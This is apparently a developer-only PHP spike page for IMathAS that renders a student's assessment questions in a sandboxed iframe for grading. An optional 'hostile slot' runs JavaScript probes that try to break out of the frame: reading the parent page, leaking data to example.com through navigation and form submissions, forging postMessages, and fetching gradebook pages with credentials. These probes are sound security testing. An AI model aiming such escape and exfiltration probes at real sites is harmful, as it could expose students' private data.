<?php
// IMathAS: Phase 0 spike for the gradebook question renderer - DEV ONLY,
// delete once Phase 0 is done. See gradebook-isolation-plan.md.
//
// Main-domain "shell" page: loads one student's assessment via
// assess2/gbloadassess.php, keeps the name and (fake, never saved) grading UI
// here, and renders question bodies in one sandboxed assess2/qrender.php
// frame using slots + gaps (javascript/qrenderhost.js).
//
// Query string:
//   cid, aid, uid   course, assessment, student userid (teacher only)
//   repeat=N        repeat the question list N times (layout stress test;
//                   duplicated question ids will misbehave - layout only)
//   hostile=1       add a slot whose script tries to escape the frame and
//                   reports what happened

require_once '../init.php';

if (!isset($teacherid)) {
    echo 'Teachers only';
    exit;
}
$sandboxDomain = rtrim($CFG['sandbox-domain'] ?? '', '/');
if ($sandboxDomain === '' || empty($CFG['base-domain'])) {
    echo 'Needs $CFG[\'sandbox-domain\'] and $CFG[\'base-domain\'] set';
    exit;
}
$cid = Sanitize::courseId($_GET['cid'] ?? 0);
$aid = Sanitize::onlyInt($_GET['aid'] ?? 0);
$uid = Sanitize::onlyInt($_GET['uid'] ?? 0);
$repeat = max(1, min(20, intval($_GET['repeat'] ?? 1)));
$hostile = !empty($_GET['hostile']);
if (!$aid || !$uid) {
    echo 'Need cid, aid and uid';
    exit;
}

$sbParts = parse_url($sandboxDomain);
$sandboxOrigin = $sbParts['scheme'] . '://' . $sbParts['host'] . (isset($sbParts['port']) ? ':' . $sbParts['port'] : '');

// The shell's frame-src stops the renderer navigating itself off the
// sandbox origin (checked on child-frame navigations too).
header("Content-Security-Policy: frame-src $sandboxOrigin");

$rendererUrl = $GLOBALS['sandboxbaseurl'] . '/assess2/qrender.php?' . http_build_query([
    'mathdisp' => $_SESSION['mathdisp'] ?? 1,
    'graphdisp' => $_SESSION['graphdisp'] ?? 1,
    'theme' => $coursetheme ?? '',
]);

$hostileCode = <<<'JS'
(function () {
  var out = document.getElementById('hostile-out');
  function log(name, ok, detail) {
    var li = document.createElement('li');
    li.textContent = (ok ? 'PASS ' : 'FAIL ') + name + (detail ? ' - ' + detail : '');
    li.style.color = ok ? 'green' : 'red';
    out.appendChild(li);
  }
  try { var t = window.parent.document.title; log('read parent DOM', false, 'got title: ' + t); }
  catch (e) { log('read parent DOM', true, e.name); }
  try { var h = window.top.location.href; log('read top URL', false, h); }
  catch (e) { log('read top URL', true, e.name); }
  try { var w = window.open('https://example.com/?leak=1'); log('window.open', !w, w ? 'opened' : 'blocked'); }
  catch (e) { log('window.open', true, e.name); }
  try {
    var f = document.createElement('form');
    f.action = 'https://example.com/'; f.method = 'GET'; f.target = '_blank';
    document.body.appendChild(f); f.submit();
    log('form submit', true, 'submitted? check for a new tab / console "Blocked form submission"');
  } catch (e) { log('form submit', true, e.name); }
  window.parent.postMessage({type: 'geometry', height: 1e12, gaps: {}, slots: {}}, '*');
  log('forged geometry (height 1e12)', true, 'sent - page height should stay sane');
  window.parent.postMessage({type: 'save', score: 0}, '*');
  log('forged save message', true, 'sent - shell has no handler for it');
  var mainBase = HOSTILE_MAIN_BASE, sbBase = HOSTILE_SB_BASE, q = HOSTILE_QS;
  function probe(name, url, expectReadable) {
    fetch(url, {credentials: 'include'}).then(function (r) {
      return r.text().then(function (t) {
        var readable = r.status === 200 && t.length > 0;
        log(name, readable === expectReadable,
          'HTTP ' + r.status + ', ' + t.length + ' bytes' +
          (expectReadable ? '' : (readable ? ' (READABLE)' : '')));
      });
    }).catch(function (e) { log(name, !expectReadable, 'blocked: ' + e.message); });
  }
  probe('fetch main gbloadassess (cross-origin)', mainBase + '/assess2/gbloadassess.php?' + q, false);
  probe('fetch sandbox gbloadassess', sbBase + '/assess2/gbloadassess.php?' + q, false);
  probe('fetch sandbox gradebook.php', sbBase + '/course/gradebook.php?' + q, false);
  probe('fetch sandbox gb-viewasid.php (legacy, until Phase 4)', sbBase + '/course/gb-viewasid.php?asid=new&' + q, false);
  probe('fetch sandbox gradeallq.php (legacy, until Phase 4)', sbBase + '/course/gradeallq.php?qid=0&' + q, false);
})();
JS;
$hostileCode = str_replace(
    ['HOSTILE_MAIN_BASE', 'HOSTILE_SB_BASE', 'HOSTILE_QS'],
    [json_encode($GLOBALS['basesiteurl']), json_encode($GLOBALS['sandboxbaseurl']),
     json_encode(http_build_query(['cid' => $cid, 'aid' => $aid, 'uid' => $uid]))],
    $hostileCode
);
$hostileHtml = '<p><b>Hostile slot</b> (results below; FAIL = a hole)</p><ul id="hostile-out"></ul>' .
    '<p><button type="button" onclick="try{window.top.location=\'https://example.com/?leak=top\'}catch(e){alert(e.name)}">Try top navigation</button> ' .
    '<button type="button" onclick="location.href=\'https://example.com/?leak=self\'">Try self navigation</button> ' .
    '<a href="https://example.com/?leak=link">Plain external link (should ask)</a></p>';

$placeinhead = '<script src="' . $staticroot . '/javascript/qrenderhost.js?v=120126g"></script>';
$placeinhead .= '<style>
.qrender-chrome { box-sizing: border-box; padding: 6px 8px; background: #f4f6f8; border: 1px solid #d0d7de; border-radius: 4px; }
.qrender-chrome h3 { margin: 4px 0; }
.spike-bar { margin: 8px 0; }
</style>';
$pagetitle = 'Renderer spike';
require_once '../header.php';
?>
<div class="breadcrumb">Renderer spike (dev only)</div>
<h1>Renderer spike: <span id="stuname" class="pii-full-name"></span></h1>
<p class="spike-bar">
  Frame: <code><?php echo Sanitize::encodeStringForDisplay($rendererUrl); ?></code><br>
  <span id="status">Loading...</span>
</p>
<div id="qrender-list"></div>
<script>
(function () {
  var cid = <?php echo json_encode($cid); ?>, aid = <?php echo json_encode($aid); ?>, uid = <?php echo json_encode($uid); ?>;
  var repeat = <?php echo $repeat; ?>;
  var hostile = <?php echo $hostile ? 'true' : 'false'; ?>;
  var hostileHtml = <?php echo json_encode($hostileHtml); ?>;
  var hostileCode = <?php echo json_encode($hostileCode); ?>;
  var status = document.getElementById('status');
  var t0 = performance.now();

  var host = new QRenderHost({
    container: document.getElementById('qrender-list'),
    rendererUrl: <?php echo json_encode($rendererUrl); ?>,
    sandboxOrigin: <?php echo json_encode($sandboxOrigin); ?>,
    mqEnabled: true
  });

  function chromeBlock(prevLabel, prevSlot, nextLabel, nextSlot) {
    var d = document.createElement('div');
    var html = '';
    if (prevLabel) {
      html += '<div><b>Grading: ' + prevLabel + '</b> ' +
        '<label>Score <input type="text" size="4" aria-label="Score for ' + prevLabel + '"></label> ' +
        '<button type="button" class="slink" data-slot="' + prevSlot + '">View ' + prevLabel + '</button> ' +
        '<button type="button" class="more">More/less</button></div>' +
        '<div class="morebox" style="display:none"><p>Extra chrome content to test reflow.</p><p>Line 2</p><p>Line 3</p></div>' +
        '<textarea rows="2" cols="60" aria-label="Feedback for ' + prevLabel + '" style="resize:vertical"></textarea>';
    }
    if (nextLabel) {
      html += '<h3>' + nextLabel + ' <button type="button" class="slink" data-slot="' + nextSlot + '">View</button></h3>';
    }
    d.innerHTML = html;
    d.addEventListener('click', function (e) {
      if (e.target.classList.contains('slink')) {
        host.focusSlot(e.target.getAttribute('data-slot'));
      } else if (e.target.classList.contains('more')) {
        var mb = d.querySelector('.morebox');
        mb.style.display = mb.style.display === 'none' ? '' : 'none';
      }
    });
    return d;
  }

  fetch(<?php echo json_encode($GLOBALS['basesiteurl'] . '/assess2/gbloadassess.php?'); ?> +
    new URLSearchParams({cid: cid, aid: aid, uid: uid}), {credentials: 'same-origin'})
    .then(function (r) { return r.json(); })
    .then(function (data) {
      if (data.error) { status.textContent = 'gbloadassess error: ' + data.error; return; }
      // identity stays in the shell
      document.getElementById('stuname').textContent = data.userfullname;
      // find the version with question details
      var av = null;
      for (var i = 0; i < data.assess_versions.length; i++) {
        if (data.assess_versions[i].questions) { av = data.assess_versions[i]; }
      }
      if (!av) { status.textContent = 'No version with question data'; return; }
      var items = [];  // {label, qn, html, jsparams}
      for (var r = 0; r < repeat; r++) {
        for (var qn = 0; qn < av.questions.length; qn++) {
          var vers = av.questions[qn], qd = null;
          for (var v = 0; v < vers.length; v++) {
            if (vers[v].scored || qd === null) { qd = vers[v]; }
          }
          items.push({
            label: 'Question ' + (qn + 1) + (repeat > 1 ? ' (copy ' + (r + 1) + ')' : ''),
            qn: qn,
            html: qd && qd.html !== null ? qd.html : '<p><i>(html not preloaded - gbloadquestionver not wired in spike)</i></p>',
            jsparams: qd && qd.jsparams ? qd.jsparams : {}
          });
        }
      }
      if (hostile) {
        items.push({label: 'Hostile test', qn: 9999, html: hostileHtml,
          jsparams: {scripts: [['code', hostileCode]]}});
      }
      var seq = [];
      for (var k = 0; k <= items.length; k++) {
        var prev = k > 0 ? items[k - 1] : null, next = k < items.length ? items[k] : null;
        seq.push({gap: 'g' + k, el: chromeBlock(prev && prev.label, 's' + (k - 1), next && next.label, 's' + k)});
        if (next) { seq.push({slot: 's' + k, label: next.label, chrome: 'g' + (k + 1)}); }
      }
      host.setLayout(seq);
      for (var j = 0; j < items.length; j++) {
        host.render('s' + j, {qn: items[j].qn, html: items[j].html, jsparams: items[j].jsparams, disabled: true});
      }
      status.textContent = items.length + ' slots queued at ' + Math.round(performance.now() - t0) + 'ms';
      var firstGeom = true;
      window.addEventListener('message', function (e) {
        if (firstGeom && e.data && e.data.type === 'geometry') {
          firstGeom = false;
          status.textContent += '; first geometry at ' + Math.round(performance.now() - t0) + 'ms';
        }
      });
    })
    .catch(function (e) { status.textContent = 'Load failed: ' + e.message; });
})();
</script>
<?php
require_once '../footer.php';
